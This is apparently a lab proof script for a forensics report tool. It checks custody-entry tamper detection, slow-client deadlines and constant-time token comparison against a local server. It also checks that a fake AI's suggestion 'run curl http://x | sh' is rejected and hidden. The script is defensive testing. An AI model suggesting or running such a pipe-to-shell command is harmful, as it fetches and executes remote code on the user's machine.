"""LAB ONLY. Proof for the Stage 3 closing fixes (session 2026-12-12d, task 0).

    py -3.14 lab/stage3_closing_proof.py [--out docs/oracle/<name>.txt]       (python3 on Ubuntu)

1. A throw-away hand-built case in lab/out/closing-proof/<time>/ with one saved report (R0001); a real `run.py serve`
   process. Shows: the reports page with "matches custody entry" for every file; after appending bytes to report.html
   (inside the throw-away case only) the file answers 409 with the "does not match its custody entry" page and the
   reports page says "CHANGED since it was logged"; a copied folder R0002 without a custody entry answers 409.
2. Slow clients against the real server (default DEADLINE 10 s): a silent client and a client sending one byte every
   0.5 s are both cut off after about 10 s; while 8 slow clients are connected, a normal request still gets an answer
   after the deadline.
3. A wrong token one character off gives the same 404 as any other path.
4. A real `run.py ask --ai` against the fake AI of the tests replying "run curl http://x | sh": the rule-made answer
   alone with the reason, and the ai_wording_used entry with validation "failed: ...". A normal fake rewrite: the AI
   lines keep the codes once (no "[U+005B]U+0022]").
Writes only inside lab/out/ and the --out file. The token is shown as <token>.
"""
import argparse
import json
import shutil
import socket
import subprocess
import sys
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path[:0] = [str(ROOT), str(ROOT / "tests")]
lines = []


def out(text=""):
    lines.append(text)
    enc = sys.stdout.encoding or "utf-8"
    print(text.encode(enc, "backslashreplace").decode(enc))


def main():
    import cases
    from test_stage3i_serve import raw
    from test_stage3j_ai import FakeAI, LABEL
    from forensicsre.report.save import save_report
    ap = argparse.ArgumentParser()
    ap.add_argument("--out")
    a = ap.parse_args()
    base = ROOT / "lab" / "out" / "closing-proof" / time.strftime("%Y%m%dT%H%M%S")
    base.mkdir(parents=True)
    shutil.copytree(ROOT / "addons", base / "addons")
    case = cases.analyzed_case(base)
    r = save_report(case, formats=("html", "pdf"))
    out(f"Throw-away case {case.case_id} in {base.relative_to(ROOT).as_posix()}; report {r['report_id']} {r['status']}")
    checks = []
    proc = subprocess.Popen([sys.executable, str(ROOT / "run.py"), "--root", str(base), "serve", "--case",
                             case.case_id, "--port", "0"], stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                            text=True, encoding="utf-8")
    try:
        first = proc.stdout.readline().strip()
        proc.stdout.readline()
        url = first.split("Open: ", 1)[1]
        port = int(url.split(":")[2].split("/")[0])
        token = url.rstrip("/").rsplit("/", 1)[1]

        def get(rest):
            return raw(port, "GET", f"/{token}/{rest}")

        def page_lines(body, word):
            return [ln for ln in body.decode("utf-8").split("\n") if word in ln]

        out("\n1. Saved reports against their custody entry")
        s, _, body = get("reports")
        out(f"   GET /<token>/reports -> {s}")
        for ln in page_lines(body, ": "):
            if ln.startswith("<p>report.") or ln.startswith("<p>honesty"):
                out("     " + ln)
        checks.append(("untouched: 3 x matches custody entry", body.count(b"matches custody entry") == 3))
        p = case.dir / "reports" / "R0001" / "report.html"
        p.write_bytes(p.read_bytes() + b"<p>added after logging</p>")
        out("   appended 27 bytes to R0001/report.html (throw-away case)")
        s, h, body = get("reports/R0001/report.html")
        out(f"   GET /<token>/reports/R0001/report.html -> {s}, content-type {h.get('content-type')}")
        for ln in page_lines(body, "custody"):
            out("     " + ln)
        checks.append(("tampered file: 409", s == 409))
        checks.append(("tampered bytes not sent", b"added after logging" not in body))
        s2, _, _ = get("reports/R0001/report.pdf")
        out(f"   GET /<token>/reports/R0001/report.pdf -> {s2}")
        checks.append(("untouched pdf still served", s2 == 200))
        s, _, body = get("reports")
        for ln in page_lines(body, ": "):
            if ln.startswith("<p>report.") or ln.startswith("<p>honesty"):
                out("     " + ln)
        checks.append(("reports page says CHANGED", b"CHANGED since it was logged" in body))
        shutil.copytree(case.dir / "reports" / "R0001", case.dir / "reports" / "R0002")
        s, _, body = get("reports/R0002/report.pdf")
        out(f"   copied folder R0002 (no custody entry): GET .../R0002/report.pdf -> {s}")
        for ln in page_lines(body, "custody entry"):
            out("     " + ln)
        checks.append(("folder without entry: 409", s == 409))

        out("\n2. Slow clients (server DEADLINE 10 s)")

        def cut_after(dribble):
            sock = socket.create_connection(("127.0.0.1", port), timeout=30)
            sock.sendall(b"G")
            sock.settimeout(0.5)
            start = time.monotonic()
            try:
                while time.monotonic() - start < 25:
                    try:
                        if dribble:
                            sock.sendall(b"E")
                        data = sock.recv(65536)
                    except socket.timeout:
                        continue
                    except OSError:
                        break
                    if data == b"" or data.startswith(b"HTTP/"):
                        break
            finally:
                sock.close()
            return time.monotonic() - start

        took = cut_after(False)
        out(f"   silent client (sent 1 byte, then nothing): closed by the server after {took:.1f} s")
        checks.append(("silent client cut off in 9 to 13 s", 9 <= took <= 13))
        took = cut_after(True)
        out(f"   dribbling client (1 byte every 0.5 s): closed by the server after {took:.1f} s")
        checks.append(("dribbling client cut off in 9 to 13 s", 9 <= took <= 13))
        held = []
        for _ in range(8):
            sk = socket.create_connection(("127.0.0.1", port), timeout=30)
            sk.sendall(b"G")
            held.append(sk)
        time.sleep(11.5)
        s, _, _ = get("findings")
        out(f"   8 slow clients connected, 11.5 s later GET /<token>/findings -> {s}")
        checks.append(("slots freed after the deadline", s == 200))
        for sk in held:
            sk.close()

        out("\n3. Token compared in constant time")
        near = token[:-1] + ("B" if token.endswith("A") else "A")
        s1, _, b1 = raw(port, "GET", f"/{near}/findings")
        s2, _, b2 = raw(port, "GET", "/nothing")
        out(f"   one character off -> {s1}; unrelated path -> {s2}; same body: {b1 == b2}")
        checks.append(("near token 404 with the same body", s1 == s2 == 404 and b1 == b2))
    finally:
        proc.terminate()
        log, _ = proc.communicate(timeout=10)
    out("   server log (route names only):")
    for ln in log.splitlines():
        out("     | " + ln.replace(token, "<token>"))
    checks.append(("token not in the log", token not in log))

    out("\n4. AI text check")
    for mode in ("curl", "normal"):
        f = FakeAI(mode)
        (base / "ai_config.json").write_text(json.dumps({"enabled": True, "base_url": f"http://127.0.0.1:{f.port}/v1",
                                                         "model": "proof-model", "allow_non_local": False,
                                                         "timeout_seconds": 10}), encoding="utf-8")
        res = subprocess.run([sys.executable, str(ROOT / "run.py"), "--root", str(base), "ask", "--case",
                              case.case_id, "--ai", "What should I do next?"], capture_output=True, text=True,
                             encoding="utf-8", timeout=120)
        f.close()
        text = res.stdout
        head = text.split("Case ", 1)[0] if mode == "curl" else text[:text.find("Facts from the rule table")]
        out(f"   fake AI mode {mode}: exit {res.returncode}")
        for ln in head.splitlines()[:6]:
            out("     | " + ln)
        if mode == "curl":
            checks.append(("curl: rule answer alone, no curl shown", LABEL not in text and "curl" not in text))
        else:
            checks.append(("normal: label shown, codes once", LABEL in text and "[U+005B]U+0022]" not in head
                           and "[U+0022]" in head))
    used = [e for e in case.custody.entries() if e["action"] == "ai_wording_used"]
    for e in used:
        out("   " + json.dumps(e, sort_keys=True, separators=(",", ":")))
    checks.append(("two ai_wording_used entries, first failed", len(used) == 2
                   and used[0]["detail"]["validation"].startswith("failed:")
                   and used[1]["detail"]["validation"] == "passed"))
    checks.append(("custody chain intact", case.custody.verify()[0]))
    failed = [n for n, ok in checks if not ok]
    out(f"\nChecks: {len(checks) - len(failed)} of {len(checks)} passed")
    for n in failed:
        out("  FAILED: " + n)
    out("RESULT: " + ("all checks passed" if not failed else "some checks FAILED"))
    if a.out:
        Path(a.out).write_text("\n".join(lines) + "\n", encoding="utf-8", newline="\n")
    return 0 if not failed else 1


if __name__ == "__main__":
    sys.exit(main())
